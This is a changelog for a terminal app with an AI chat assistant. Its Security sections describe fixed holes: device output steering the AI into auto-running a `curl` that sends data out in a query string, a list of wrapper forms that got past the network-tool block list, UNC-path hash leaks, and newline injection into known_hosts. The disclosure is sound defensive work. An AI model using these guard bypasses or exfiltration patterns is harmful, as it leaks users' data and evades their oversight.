- **AI auto-execute: more ways past the guard on data-sending commands.** v2.1.0-beta8 made the guard look behind wrapper words such as `bash -c`, `env` and `timeout`. It still missed a number of other forms, each of which put `curl`, `wget` or a similar tool where the guard did not look: `command curl …`, `exec curl …`, a leading `X=1 curl …`, wrappers that take their own argument first (`flock /tmp/l curl …`, `chroot`, `runuser -u alice`, `taskset`), multi-call binaries (`busybox wget …`), commands run inside something else (`docker exec web curl …`, `ip netns exec`, `find … -exec curl`), and PowerShell's `iex (iwr …)`. All of these are now held for review. `command -v curl` — asking whether curl is installed — still auto-executes, like `which curl`.

  As before, this is reachable only with **Auto-execute safe commands** switched on, which is not the default.

- **A network path written with mixed slashes slipped past the check that refuses network paths.** HoTTY refuses a path such as `\\server\share\key` for SSH keys, log folders, the File Server root and similar fields, because opening one makes Windows sign in to that server and hand it a hash of your Windows password. Windows reads `\/server\share` and `/\server\share` as the same path, and the check did not. A host tree file imported from someone else could carry such a key path. Both forms, and the `\??\` form, are now refused.

- **The TFTP server set aside disk space on the sender's word.** An upload request states its size, and HoTTY reserved that much on disk before any data arrived — so one request, which on UDP needs no connection and can carry a forged sender, could fill the disk. It only mattered with **Allow uploads (write)** switched on (off by default). The file now grows as data actually arrives.

- **Less for a page to reach.** Commands nothing in HoTTY used — a native context-menu stub, a confirmation dialog helper along with the permission only it needed, and five superseded GCP IAP commands — have been removed.

## v2.1.0-beta8

**Every dialog now behaves like a window, and they all come from the same place.** Dragging a dialog's bottom-right corner used to grow its top-left as well, the grip tracked at half the cursor's speed, and releasing a Settings resize with the pointer off the dialog closed it. Those were three unrelated bugs in a convention that had been written out as CSS values and copied into sixteen stylesheets. All 17 dialogs now render through one shared shell — which also fixes three bugs that had already shipped. This release closes two security holes as well; if you use AI auto-execute, **Security** below is the section to read.

### New Features

- **The Add Host form can set an SSH key, its passphrase and a jumpbox.** Those three fields existed only in the New Session dialog, so a host added from the tree could not be given a key without going somewhere else to do it. The key row is the same one the session dialog uses: a free-text path, a Browse button, and a picker listing the keys in `~/.ssh`. The picker's last entry generates a new key and puts it straight into the field, so a host that needs a key can get one without leaving the form.

  `~/.ssh` is read only while those fields are on screen and the host is SSH — with the form closed, or the protocol set to Telnet, there is no disk access at all. A passphrase typed here goes through the same Windows DPAPI path as every other credential in the tree.

### Improvements

- **Dialogs resize from any edge or corner, move by their title bar, and stay where they are put.** The opposite edge holds still while you drag, the way a window border does. The eight grab areas draw nothing; the cursor is the affordance.

  Size is remembered and shared by every window. Position deliberately is not — a dialog always opens centred, which is the one behaviour that cannot strand it off-screen after a monitor change.

- **One shell for all 17 dialogs.** Overlay, box, header, close button, footer, focus trap, Escape handling and stacking order now have exactly one definition each. The overlay alone had been copied into sixteen stylesheets and the box into thirteen — roughly 77 rule blocks, now one set — alongside three hand-maintained lists of dialog class names that had each fallen behind. Stacking order is no longer written by hand either: the dialog opened last is in front, wherever in the app it is rendered.

- **A dialog holding a form no longer closes when you click the backdrop.** Losing half-typed connection details to a stray click is worse than reaching for Escape. Reference dialogs — Help, Third-Party Licenses — still close that way.

### Bug Fixes

- **Opening Help before Settings showed an unstyled box.** Help borrowed Settings' styling without importing it. Both load on demand and the styles ship with Settings, so whichever you opened second looked right and whichever you opened first did not.

- **A Web Browser pane painted over dialogs.** The embedded browser is a native child view that sits above the page, so it is hidden while a dialog is open — but the list of dialogs to check for had missed three of them.

- **A long host form ran off the bottom of the screen with its buttons out of reach.** The shared host-edit dialog set no maximum height.

- **Buttons in five places rendered as bare browser buttons.** The bookmark tree, "Save to host tree", the Add Bookmark dialog, the SSH key generator and the host form all took their button styling from a stylesheet that loads only with the New Session dialog — so until you had opened that once in a session, those buttons were unstyled. The definitions moved to the always-loaded stylesheet. This is the same fault as the Help one above, which is why the fix has the same shape.

- **The crash screen could be painted underneath an open dialog.** HoTTY's error panel is the one screen that deliberately does not use the shared dialog shell: it reports render failures, so it must not depend on the component it may have to report on. That also means its stacking position cannot be assigned automatically, and the value written by hand put it level with the base of the dialog stack. It now sits above everything, and has the backdrop blur every other overlay already had.

- **A help tooltip inside a deeply stacked dialog was hidden behind that dialog.** Tooltips had a hand-picked stacking value that sat inside the range dialogs use.

- **The Log Viewer's refresh button changed shape with the terminal font.** Its label used the monospace font you pick for terminals instead of the interface font.

### Security

- **AI auto-execute: one wrapper word walked past the guard on commands that can send data off the machine.** HoTTY refuses to auto-run `curl`, `wget`, `nc`, `nmap` and the like however the model rates them, because a plain GET carrying data in its query string reads as harmless and is a working way to ship whatever is already in the AI's context off the box. That guard examined only the first word of a command, so prefixing anything at all — `bash -c 'curl …'`, `env curl …`, `timeout 5 curl …`, `echo x | xargs curl …` — meant it saw `bash`, `env`, `timeout` or `xargs`, none of which is a transfer tool, and passed the command to the model instead.

  The guard now examines every position in a command that names a program to run, rather than only the first. Nothing that merely *mentions* one of these tools is affected: `grep ssh /etc/passwd`, `which curl` and `ls /etc/ssh` auto-execute exactly as before, and so do `git status`, `find`, `less` and `timeout 5 ping` — being a wrapper is not itself disqualifying, only a transfer tool behind one is.

  This was only ever reachable with **Auto-execute safe commands** switched on, which is not the default; the default asks first. Terminal output is fed to the model, so the realistic route to it was a hostile or compromised device on the other end of a watched session.

- **A jumpbox was the one connect path that did not check its host field.** Direct SSH and Telnet have always validated the host, and that is what keeps the `known_hosts` file's one-record-per-line format intact. The jumpbox did not — and its host value becomes the host pattern of the record written when you accept a host key. A value containing a newline therefore wrote *two* records, so a single "Accept & remember" on the bastion could pin an attacker-chosen key for a completely unrelated host, which would afterwards connect with no warning at all. The host field is free text and also arrives from an imported `.htree`, so this check was the only thing in the way.

  A jumpbox now validates its host exactly as direct SSH does, with the same length limits on username, password, passphrase and key path. Separately, the `known_hosts` writer itself now refuses a host that cannot form a valid record, so no future code path can inject one by forgetting its own validation.

## v2.1.0-beta7

**Sorting a host into its NetBox folder no longer means sorting the whole tree.** The IP-range placement added in beta6 could only be run over everything at once, and only from a right-click on the tree's empty background. That is the wrong shape for the common question — this one host, which folder does it belong in? — and the right-click on empty space is not a place anyone looks. Both are fixed here.

### New Features

- **Move one host by its IP range, from that host's own right-click menu.** The entry names the folder whose range covers the address. Clicking it moves the host and opens the receiving folder, so the move is visible rather than something you have to go and confirm. There is no preview step: the destination is written in the label, and reading it before clicking is the confirmation.

  When the host will not move, the entry stays and says why instead of disappearing — it is already in that folder, no folder covers the address, more than one folder does, or what is in the address field is not an address. A menu that silently drops the option cannot answer "why did this one not move?". Where two folders claim the same range HoTTY still refuses to choose: it names both and moves nothing. The entry is hidden only when IP-range placement is switched off or nothing in the tree carries a range, where a line about matching would be noise.

### Improvements

- **The whole-tree sort is now a button in Settings, NetBox.** It is the same preview over the same scope that beta6 put on the tree's empty background; it has simply moved next to the setting that turns the feature on, which is where people were looking for it. It stays disabled until the host tree has finished decrypting at startup — a scan started before that reads an empty tree and reports nothing to do, which looks exactly like a feature that does not work.

- **Tab names follow the interface language.** The Features menu was translated but the tabs it opened were not, so a Japanese interface offered "ログビューア" and then labelled the resulting tab "Log Viewer". A feature tab now takes its name from the same string as the menu entry that created it, in all eight languages. A Web Browser tab still shows the site it is on.

- **A disabled button in Settings now looks disabled.** Settings buttons dim and refuse the cursor like every other button in the app. Until now a settings button that could not be pressed was pixel-identical to one that could — including the new whole-tree sort button above, which spends the first moment after the window opens waiting for the tree.

### Bug Fixes

- **Escape closed the whole Settings window instead of the dialog on top of it.** Every open dialog registers to receive Escape, and only the frontmost one should get it. The registration was keyed on the callback, which each dialog recreates on every render, so any repaint behind an open dialog quietly re-registered the window underneath as the frontmost recipient. A dialog's place in that order is now fixed when it opens, and nothing that happens afterwards can move it.

- **"Moved 1 hosts."** Both the sort preview's result and the new per-host entry counted in the plural regardless of how many hosts moved.

- **Theme and bookmark files report failures in words.** Saving or deleting a custom theme, and importing or exporting Web Browser bookmarks, could put the operating system's own wording on screen — "Access is denied. (os error 5)". These paths now go through the same conversion the rest of the app's file handling already used.

## v2.1.0-beta6

**HoTTY can make your SSH keys, the AI Chat can have a window of its own, and NetBox can sort your hosts by IP address.** Three separate additions, each removing a job you currently do somewhere else: generating a key in another tool and copying the file path in, giving up the whole window to a conversation, and deciding by hand which site folder a host belongs in.

### New Features

- **SSH keys, made and managed inside HoTTY.** A new **SSH Keys** tab in Settings generates a key pair and lists the ones already in your `.ssh` folder. Ed25519, ECDSA (P-256/384/521) and RSA (2048/3072/4096) are offered; a passphrase is optional and the dialog says plainly what you give up by leaving it out. Keys are written as ordinary OpenSSH files, not a HoTTY-only format, so PuTTY, WinSCP and the `ssh` command read the same key — and each new key has its permissions tightened so only your account can open it. Every row can copy the public key, save it to a file, or show the single line to paste into `authorized_keys` on the server, which is the step that usually sends you looking for documentation. Deleting is restricted to keys HoTTY created: the tab will not remove a key it did not write, and says so rather than failing silently.

  The connection form gained the other half of this. The private-key box is now a picker over the same keys, with **Generate a new key…** at the bottom — generate, and the key is filled into the connection you were in the middle of setting up.

- **AI Chat in a window of its own.** The AI Chat pane can move out into its own window and back again, so a conversation no longer competes with the terminal for the same screen. Everything travels together: the conversations, the terminals they watch, and any terminals the AI opened for itself. That window can be pinned above other applications, and remembers where you put it and how big you made it.

  The move is refused while a reply is streaming, a command is running, or something is waiting for your answer — one conversation exists in exactly one place, and interrupting it mid-thought would lose the part that has not arrived yet. Closing the AI Chat window asks first whenever there is something to lose, and counts it: how many conversations end, and how many terminals the AI opened go with them. A terminal tab's right-click menu also gained **Watch in the AI Chat window**, which hands that terminal over, opening the window if there is not one yet.

- **Sort hosts into folders by IP address.** Turn on **Placing hosts by IP** in the NetBox tab and the sync also reads the prefixes registered against each Region and Site, which gives every synced folder a set of IP ranges. While it is off, prefixes are not fetched at all. Two things follow from turning it on.

  In the New Session form, typing an address names the folder that covers it and preselects it, so saving lands in the right site without scrolling the tree. Where more than one folder covers the address, HoTTY names them and picks none — see below.

  For hosts you already have, **Sort by IP Range…** on a folder's right-click menu (or the tree background, for everything) matches every host against those ranges and shows the result before doing anything: what would move and where, what is already in the right place, what no folder covers, and what more than one folder claims. Nothing moves until you press the button, and unticking a row leaves that host alone.

  **Where two folders claim the same range, HoTTY does not choose.** Reusing the same private range at every site is normal, and a tool that guesses in that situation files hosts in the wrong place quietly. Those hosts are listed, left where they are, and the reason is stated — narrow the match to one folder's subtree, or fix the overlap in NetBox.

- **A folder now shows what it holds.** Selecting a folder puts a details panel where the connection form sits: whether it came from NetBox and as what (Region or Site), the IP ranges on it, how many folders and hosts sit directly inside, and a marker on any host whose address falls outside every range on the folder. It is deliberately read-only — every action a folder has already lives on its right-click menu, with the confirmations that belong there. Region and Site folders also carry their own glyphs now, so a folder NetBox names is distinguishable from one you made at a glance.

### Improvements

- **Terminal names are shared between windows.** A terminal watched from another window used to read as a bare IP address, because only the backend's view of it — host and protocol — crossed the window boundary, and the name you gave it did not. This matters far more now that an AI Chat window watches nothing *but* other windows' terminals. Names now travel, and a reconnect rebinds to the right terminal again.

- **The NetBox connection test says what actually happened.** Pressing Connect used to leave you guessing between a wrong address, a wrong token, and a server that is not a NetBox. It now distinguishes them: connected (naming the NetBox version), reached a NetBox that refused the token, something answered but is not a NetBox API, and nothing reachable at that address.

- **The SSH algorithm list is grouped.** Server Host Key and Key Exchange are now separate, labelled categories instead of one long list.

- **The NetBox tab reports what prefix placement actually did.** How many folders ended up carrying ranges, how many prefixes were skipped because they hang off something HoTTY does not mirror, and how many could not be read as a CIDR at all — each counted separately. This feature's quietest failure is a NetBox whose prefixes all hang off locations: no error, no changed folder, and "placement does nothing" looks exactly like "placement is broken". These numbers are the difference.

### Bug Fixes

- **A click inside the key-generation dialog no longer clears the connection behind it.** The new dialog was not registered with the connection dialog's click handling, so every click inside it — a text field, the algorithm list, even Cancel — reached through and deselected the host you were setting the key up for. Generating a key then filled it into a blank form instead of that host. The same reach-through cleared the form when the Sort by IP Range dialog was dismissed by clicking outside it.

- **Two new dialogs now match the rest.** Their title and button text sized one step larger than every other dialog in the app, and one title inherited the browser's bold instead of the app's.

### Security

- **An IPC permission the app never used has been withdrawn.** The always-on-top permission granted to the web layer was left over: pinning goes through HoTTY's own backend command, which does not use that route at all. Removing it changes nothing you can see and narrows what the interface could ask for if it were ever compromised.

- **Passphrases are redacted from diagnostics.** The interface's redaction list covered passwords but not the private-key passphrase, so it could survive into a copied diagnostic. Both `passphrase` and `privateKeyPassphrase` are now stripped alongside the rest.

- **A failure to set key permissions no longer prints a raw OS error.** The message reaching the screen on a failed IAP connection could include the operating system's own wording; the detail now goes to the log and the message stays a sentence.

## v2.1.0-beta5

**Two ways a credential could reach the disk are closed, and switching versions is one click again.** The SSH library HoTTY is built on logs the authentication request it is about to send — for password authentication, that is your username and your password, in the clear. Release builds never wrote it, because they log above the level it uses; a development build did, into the same file the Settings "Debug Log" entry asks you to attach to a bug report. Separately, the Versions tab now puts an Upgrade or Downgrade button on the version itself, instead of one install button below the list.

### Improvements

- **Every version in the list has its own button.** The Versions tab listed releases and put a single install button underneath, so choosing a version appeared to do nothing — the control that acted on the choice was somewhere else on screen. Each row now carries its own button, labelled **Upgrade** or **Downgrade** depending on which way it goes, and the version you are already running carries none, because there is nowhere to switch to. The download size moved into that button's tooltip so the list stays readable. Pressing it also selects the row, which puts the release notes — and the warning that comes with going backwards — on screen behind the confirmation dialog. Cancel now appears the moment an install starts, rather than only once the download has got far enough to report progress: the wait for the consent dialog is exactly when you might want to back out.

### Bug Fixes

- **A rejected password no longer costs a second failed login.** After a password was refused, HoTTY always tried keyboard-interactive authentication as well — even when the server's refusal did not list that method as available. Such an attempt cannot succeed, and it is not free: network equipment counts it as another failed login against its lockout threshold, and an OpenSSH server charges its failure delay again. HoTTY now offers only the methods the server said it accepts, on both direct and jump-host connections.

### Security

- **SSH credentials can no longer reach the log file.** The module in the SSH library that writes the authentication packet logs that packet's contents as it goes, at debug level. That is the username and, for password authentication, the password itself. A release build logs above that level and was never affected, but a development build wrote real credentials into the log directory — the same directory a bug report asks you to share. That module, and the SSH-agent client which dumps its buffers the same way, are now capped so that no build can write them. The SSH diagnostics that are worth having — negotiated algorithms, key-exchange progress, packet types — come from neighbouring modules and are untouched.

- **Log folders are checked for a network path before Windows is asked about them.** Asking Windows to resolve a path that names a network share makes it connect to that host and authenticate first, which is enough to hand a password hash to whoever answers. HoTTY already refused such paths everywhere it *writes* a log, but five entry points that read — listing a log folder, opening a log file, the folder-approval prompt, the ping monitor's CSV path, and the AI chat transcript — resolved the path first and only then asked whether the folder was approved. A permission check that runs second is too late. All five now refuse a network path up front. Reaching them at all requires the interface itself to be compromised, so this shuts a door rather than fixing a leak in ordinary use.

## v2.1.0-beta4

**The host tree can mirror NetBox.** If your organisation already keeps its sites in NetBox, the folder structure in the New Session dialog no longer has to be maintained by hand a second time: point HoTTY at your NetBox, and its Regions and Sites appear as folders that stay in step from then on.

### New Features

- **NetBox folder sync.** Settings has a new **NetBox** tab. Give it your NetBox address and an API token, press Connect once, and HoTTY mirrors that server's Regions and Sites into a single folder named **NetBox** at the bottom of the host tree. Nested regions come through nested. Sync runs from a button on the host tree toolbar and once at startup, and you can turn the startup one off.

  **Site folders are named `<code> <site name>`, and you choose which NetBox field holds the code** — `slug`, `facility`, `description`, or any custom field on Site. HoTTY reads the custom-field definitions off your server and lists them, so you pick from what you actually have rather than typing a guess; if the token cannot read those definitions, it says so and lets you type the key instead. Getting this wrong is normally silent — no error, no failure, just names that never change — so the tab reports how many sites had no value for the field you picked. Leave the field unset and folders keep NetBox's plain site name.

  **The split of ownership is fixed and deliberate.** NetBox owns the folder names and where folders sit *inside* the NetBox folder; you own everything else. Hosts you file into a site folder are never read, moved or reordered by a sync. Drag a folder out of the NetBox container and it stops being rearranged — only its name is kept current. Sibling order is yours after a folder is created. **Nothing is ever deleted:** a site that disappears from NetBox is greyed out and marked "not in NetBox" rather than removed, because your hosts are inside it. Renaming a region or site folder is blocked, since the next sync would undo it — a button that silently reverts itself is worse than no button. Deleting one is allowed, with a warning that the folder comes back empty on the next sync.

  The API token is encrypted with Windows DPAPI and never reaches the interface; it is stored together with the address it was issued for, so it can only ever be sent back to that server. Certificates are trusted through the Windows certificate store, and there is no option to skip verification. Only `GET` requests are ever made — HoTTY never writes to NetBox.

### Improvements

- **Dialogs keep the keyboard.** Tab now stays inside an open dialog instead of walking out into the terminal behind it, and Escape closes Settings, the theme creator and the help sheet — the help sheet had been listing "Escape — close dialog" among its own shortcuts without doing it. Where Escape answers a question it answers it the cautious way: dismissing an SSH host-key prompt rejects the key, and dismissing a "start this VM?" prompt does not start it.

- **File errors read like sentences.** Failing to read or write a log, a host-tree export, or saved provider settings used to surface the raw operating-system text — `Access is denied. (os error 5)`. These now say what happened to what: "Access denied to the log file".

### Bug Fixes

- **Closing a window stops the ping monitors it owned.** HoTTY runs every window in one process. A Ping Monitor pane's loop was not tied to its window, so closing a window left it pinging in the background for the rest of the session. Sessions, File Server instances and SNMP watchers were already cleaned up this way; ping monitors now are too.

- **A long host key no longer pushes the buttons off-screen.** The SSH host-key prompt and the "start this VM?" prompt had a scrolling body but no height limit, so a long key or a long name grew the dialog past the bottom of the screen instead of scrolling inside it — taking the Accept and Reject buttons with it.

- **The Web Browser's cookie keeper stops when the last browser pane closes.** It was started on the first browser pane and then ran every 20 seconds for the life of the app, with no way to stop it and nothing left to do.

## v2.1.0-beta3

**The host tree has a filter box.** A tree that has grown past a screenful is faster to search than to scroll, so there is now a box above it: type, and only the folders and hosts that match stay on screen. This release also closes a hole in how saved credentials were written to disk — if Windows' encryption call failed, HoTTY used to save the password anyway, in the clear.

### New Features

- **Filter the host tree.** The New Session dialog's host tree now has a filter box above it. Typing narrows the tree to what matches, by folder name, host name or address — an IAP host also matches on its project and instance, since that is what its row shows instead of an address. The username is deliberately not searched: it is not on screen, and matching on something invisible makes the results look arbitrary. Name a folder and you get that folder whole, children included, so it doubles as a way to jump to a folder and browse it. A match inside a folder you had collapsed is revealed rather than hidden, and clearing the filter puts every folder back exactly as you left it — the filter shows things open, it does not expand them. **Ctrl + F** moves to the box, Enter picks the first match and hands focus to its row so a second Enter connects, Down arrow steps into the list without selecting, and Escape clears the box before it gives the key back to the dialog. Drag-to-reorder switches off while a filter is active, because "drop after this host" cannot mean anything reliable when the hosts in between are hidden.

### Bug Fixes

- **Collapsing a folder takes one click again.** Folders are drawn open until you say otherwise, but nothing was recorded for a folder you had never touched. The first click read that missing entry as "closed" and wrote "open" — which is what was already on screen, so nothing moved and the folder only collapsed on the second click.

### Security

- **A failed encryption can no longer save a password in the clear.** Saved usernames, passwords and key passphrases are encrypted with Windows DPAPI before the host tree is written to disk. That encryption runs as one batch call, and a single failure fails the whole batch — but the failure was being swallowed, and the *unencrypted* values were handed back to the caller, which had no way to tell and stored them as if they were ciphertext. The plaintext then went to disk and was broadcast to every open HoTTY window, while the only sign was a generic error toast. Encryption now fails closed: if it cannot encrypt, nothing is written and nothing is broadcast, and the message says the host tree was not saved. Values that come back not looking like ciphertext are rejected too, so a malformed reply cannot take the same path. Decryption deliberately still fails open — leaving an unreadable credential as ciphertext is harmless, and failing there would lock you out of hosts over one bad blob.

## v2.1.0-beta2

**HoTTY can now change its own version.** Updating used to mean opening the release page, downloading the installer by hand and running it — and going back to an older build meant hunting for the tag first. Settings has a new **Versions** tab that lists every published release with its notes and installs the one you pick, forward or back. Separately, the startup update check was asking GitHub for the *latest* release, which excludes pre-releases server-side — so anyone running a beta was never notified of anything at all, including the stable release that superseded their beta. That is fixed too.

### New Features

- **Switch versions from inside HoTTY.** **Settings → Versions** lists every published release, newest first, with the release notes for whichever one you select. Pick a version and HoTTY downloads that installer itself, checks it against the checksum GitHub published for that file, and starts it as HoTTY exits — so nothing is running while files are replaced. Both directions work: upgrade to a newer build, or go back to an older one when a release does not suit you. Going back keeps your hosts, themes and saved credentials; settings that a newer version introduced are ignored rather than deleted. A release GitHub published no checksum for is still listed — its notes are worth reading — but it cannot be installed, because verifying nothing is worse than refusing. Note that these installers are not code-signed, and one downloaded this way does not carry Windows' Mark-of-the-Web, so SmartScreen will not put its usual unknown-publisher prompt in front of it; the checksum check is what stands in for that, which is why a release without one is refused outright.
- **Tab strips scroll.** Terminal tabs, AI Chat conversation tabs and the Settings tabs are now the same scrolling strip. Arrows appear at the ends **only while the row actually overflows**, so a short row looks exactly as it did before. One press moves one tab, holding repeats, and the selected tab is always brought back into view — including when something else selects it, such as a new session or a terminal the AI opened. Arrow keys move the selection and Home/End jump to the ends. Dragging a terminal tab still reorders it, which is why no strip scrolls by dragging: one gesture never has to mean two things.
- **The Settings dialog can be resized.** Drag its edge or corner to make it bigger, and double-click the edge to go back to the default. The size is remembered. The height stays fixed rather than following the active tab — sizing to content made the dialog jump every time you changed tab, and a little empty space is the quieter of the two.

### Improvements

- **Beta builds are told about updates again.** The startup check read GitHub's `/releases/latest`, which filters pre-releases out on the server. A `-betaN` build therefore compared itself against a release feed it could never appear in, and silently reported nothing to install — even when a newer beta, or the stable release that replaced it, had been out for weeks. The check now reads the full releases feed and understands how a pre-release orders against a stable one.
- **The update notification takes you to the update.** It used to send you out to the GitHub release page in a browser. It now opens **Settings → Versions**, where the notes are readable and the switch is actually performed, so there is nothing left for a browser to do. Stepping aside this way is not recorded as dismissing it — the notification returns on the next launch if you did not install anything.

### Security

- **The version switcher cannot be pointed anywhere except GitHub.** The UI never handles a download URL: it names a release tag, and HoTTY resolves that tag against the release list it fetched itself, so there is no field a crafted value could travel through. The download host is pinned to this project's own path on `github.com` over HTTPS, and every redirect hop is checked too — a redirect toward any other host stops the download rather than following it. The installer's file name is validated before anything is written to disk, and the downloaded bytes are hashed and compared with GitHub's published SHA-256 for that asset before the file can be launched at all. At most one installer image is ever kept on disk, and it is cleared on the next start.

## v2.1.0-beta1

**The AI can now open a terminal for itself.** Until now it could only work with terminals you had already connected and attached to the conversation — so a question like *"can this switch reach its default gateway?"* ended with the AI telling you which command to run somewhere else. It can now ask HoTTY to open a PC shell on your computer, or an SSH/Telnet session to a neighbour it discovered over CDP/LLDP, and carry on from there. Every request arrives as a card in the chat showing exactly what it wants to open and where the login details would come from, and nothing opens until you say so. These sessions deliberately have no tab: their output is captured for the AI, they are counted and closed automatically, and you can turn any of them into a real tab whenever you want to take over.

### New Features

- **AI-opened terminals.** When an investigation needs a terminal the AI does not have, it can request one. Two kinds are possible: a **PC shell** on your own computer — for `ping`, `tracert`, `nslookup` and the like, run from where you are sitting rather than from the device — and an **SSH or Telnet session to another device**, typically a neighbour the AI just found in CDP/LLDP output. The request appears in the conversation as a card naming the protocol, the host and port, the login name, and where the password would come from — a saved Host Tree entry, a terminal you are already watching, or nowhere at all. You approve or decline it there; the card *is* the confirmation, so nothing interrupts you with a dialog box.
- **Sessions without a tab, and a way to claim them.** An AI-opened session has no tab and no terminal on screen — its output goes to the conversation, which is the only place it was needed. Each one shows as a chip beside the terminals the conversation watches, with a counter showing how many of the allowance are in use. From a chip, or from the request card afterwards, **Open as tab** turns that session into an ordinary terminal you can type into, keeping the same connection and its scrollback. They close on their own after a period of inactivity, and always when the conversation or the window closes.
- **Credentials without the AI ever seeing them.** When the requested host matches an entry in your Host Tree, HoTTY uses that entry's saved username and password directly — the AI names the target, never the secret. Reusing the password from a terminal you are already watching is possible too, but it is off by default and always asks first, and the card says plainly when that is what a request would do. For an SSH host with no saved secret at all, the request opens the ordinary connection dialog with the protocol, host, port and username already filled in, so you only type the password.
- **Settings for how much of this to allow.** **Settings → AI** now has a section for it: whether the AI may open terminals at all (**Off**, **Ask for everything**, **Local shell auto**, or **Local shell + Host Tree hosts auto**), which shell a PC-shell request gets (PowerShell, Command Prompt or Git Bash), how many AI-opened sessions one conversation may hold, how long an unused one survives, and whether reusing a watched terminal's password is permitted at all. **The shipped default asks for every request**, and automatic opening only ever applies when you have separately turned on auto-execution, where it uses the same cancellable countdown as an auto-run command.

### Improvements

- **A command aimed at a terminal that is not there no longer runs somewhere else.** When a conversation watches several terminals, the AI tags each command with the one it means. If that name did not match anything the conversation was watching, the command used to fall back to the last-focused terminal. With AI-opened sessions appearing and disappearing that is a genuinely bad outcome — a command meant for a neighbour that has since closed could land on the core switch you were working on. The command is now refused and the AI is told why, so it can re-issue it against a terminal that actually exists.
- **The host name in an SSH or Telnet connection is checked the same way everywhere.** The strict rule the Ping Monitor already applied to its targets — a hostname, IPv4 or IPv6 literal, with no spaces, shell characters or leading dash — now also guards SSH and Telnet connection settings. This matters most for connections the AI proposes, since its output can be influenced by what a device it is watching prints.

### Security

- **Network tools can no longer auto-execute.** `curl`, `wget`, `nc`, `nmap`, `certutil`, `Invoke-WebRequest` and around twenty similar tools were deliberately left out of the auto-run whitelist, but that alone did not stop them: in the default Hybrid strategy an unlisted command is passed to the AI for judgement, and a plain `curl https://…/?data=…` looks read-only to a model — so it could run by itself and take whatever the AI had in front of it with it. Since the AI reads output from devices you are connected to, that output can steer it. These tools are now refused by a rule in the code that sits above both lists, applies to all three strategies, and cannot be removed by editing or resetting the lists. Running one by hand is unaffected.
- **Passwords in device configuration are now hidden before output is sent to the AI.** HoTTY strips secrets out of terminal output before it leaves your machine, but the rule only recognised the `key: value` and `key=value` forms. Network device configuration does not look like that — `password 7 08701E1D`, `enable secret 5 …`, `snmp-server community public RO`, `pre-shared-key …` — so a `show running-config` shipped those lines to the AI provider word for word. Space-separated device credentials are now recognised and hidden, as are private keys pasted into or printed by a session.
- **Saved credentials are no longer sent to a port the entry was not saved for.** When an AI request named a host that matched a Host Tree entry, the entry's username and password were applied but the *port* came from the request. An entry saved on port 2222 could therefore have its password offered on port 22, or on any port the request named. For SSH the host-key check would usually catch this; for Telnet nothing would, and Telnet types the saved username and password in clear text at the first prompt it sees. A saved entry is now only used when the port matches it too.
- **An automatic action can no longer run on a conversation tab you are not looking at.** Auto-execution and automatic opening both give you a few seconds to cancel — but the countdown, and its Cancel button, are only drawn for the conversation tab currently on screen. Because replies can finish on a background tab, that grace period could elapse with nothing shown and no way to intervene. Both now decline to fire on a tab that is not in front of you, leaving a button you will see when you switch to it.

## v2.0.18

**A link written by an AI, or sitting in a log file you opened, could take HoTTY's own window somewhere else.** HoTTY has always intended to hand those links to your browser rather than follow them itself — following one replaces the app you are working in with a web page that has no address bar, no back button, and no obvious way home. The check that enforced that read each link as it was *written* instead of working out where it actually *led*, and two ordinary ways of writing a web address slipped straight past it. That is fixed, and the check now also refuses to follow anything it does not recognise rather than letting it through. Alongside it, the dialog that asks your permission before terminal output is sent to an AI could end up painted over by an open Web Browser pane and become impossible to click, and a large batch of error messages and theme descriptions that stayed in English no matter which display language you chose are now translated.

### Improvements

- **Error notifications and theme descriptions now follow your display language.** Twenty-six error toasts — sign-in failures, clipboard copy failures, listener setup failures and the rest — were written in English directly in the code, so they appeared in English whichever of the eight languages you had selected. So did all 122 descriptions in **Settings → Appearance → Custom Theme Creator**, the tooltips explaining what each colour variable controls. All of them are now translated into every supported language.
- **GCP IAP connection failures are readable again.** Five ways an IAP connection could fail — the tunnel's output being cut off, and creating or checking the permissions on the SSH key file — reported the operating system's own wording, so you could be told `failed to create ~/.ssh: Access is denied. (os error 5)`. HoTTY converts connection errors into plain language everywhere else; these five paths had been missed. They now read as short sentences like *Access denied to the ~/.ssh folder*. The technical detail is still written to the debug log.

### Bug Fixes

- **The AI data-sharing consent dialog could be hidden behind a Web Browser pane.** The Web Browser pane is a real browser window supplied by Windows, and Windows draws it on top of everything HoTTY paints itself. HoTTY works around this by hiding that window whenever a dialog opens — but the consent dialog, the one that asks before any terminal output is sent to an AI provider, had never been added to the list of dialogs that trigger it. With a Web Browser pane open, the dialog could be completely covered and impossible to answer.

### Security

- **Links in AI replies and log files could navigate the app window away from HoTTY.** The guard that decides whether a link is safe to hand to your browser tested the address as written, but a browser navigates to the address once it has been *resolved* — and the two are not always the same. An address beginning `//` (no `http:` or `https:` in front of it) and an address with a line break inside the scheme both resolve to an ordinary web address while failing the guard's test, so the click was never intercepted and HoTTY's window navigated to that site in place. Reaching this needs a link you did not write — an AI reply, which can be influenced by output from a device you are connected to, or a `.md` file in your log folder. What an attacker gains is limited: pages loaded this way have no access to any of HoTTY's own functions, so the realistic risk is a convincing imitation of HoTTY in a window with no address bar. Links are now resolved before being judged, links back into the app itself are never handed outwards, and any link the guard does not recognise is now stopped rather than followed.
- **The bundled HTTP/2 library has been updated.** HoTTY's HTTP stack included a version of `h2` affected by an advisory in which empty data frames could be queued without limit. HoTTY only ever acts as a client here — for AI provider requests and the update check — while the flaw is on the side that accepts incoming frames, so practical exposure was minimal. It is updated regardless.

## v2.0.17

**Log files that are not plain text now open as what they actually are.** An AI Chat transcript in the Log Viewer used to be a wall of raw markdown — `##` headings, pipe-delimited tables, backtick fences — and a Ping Monitor CSV did not appear in the file list at all. A transcript now reads exactly as the conversation did in the AI Chat pane, and a CSV opens as a real table you can search by cell. Alongside that, the Ping Monitor stops working through its target list one host at a time: every target in a cycle is now pinged together, so a few unreachable hosts no longer hold up the whole list.

### New Features

- **AI chat transcripts read as conversations in the Log Viewer.** A `.md` chat log now renders the way the reply looked when the AI wrote it — headings, tables, lists, bold text and code blocks — instead of showing you the markdown source. The find bar searches the formatted text, and a button in the search bar switches back to the raw file whenever you want to see it. Links inside a transcript open in your browser through the same checked path the AI Chat pane uses, rather than navigating away from HoTTY. Two things are worth knowing: a search cannot match across formatting, so "bold" is not found inside `**bo**ld`, and match counts differ between the two views because the raw view can also match the markdown characters themselves. Transcripts larger than 2 MB stay as plain text — formatting is done in a single pass, and a file that size would lock up the pane.
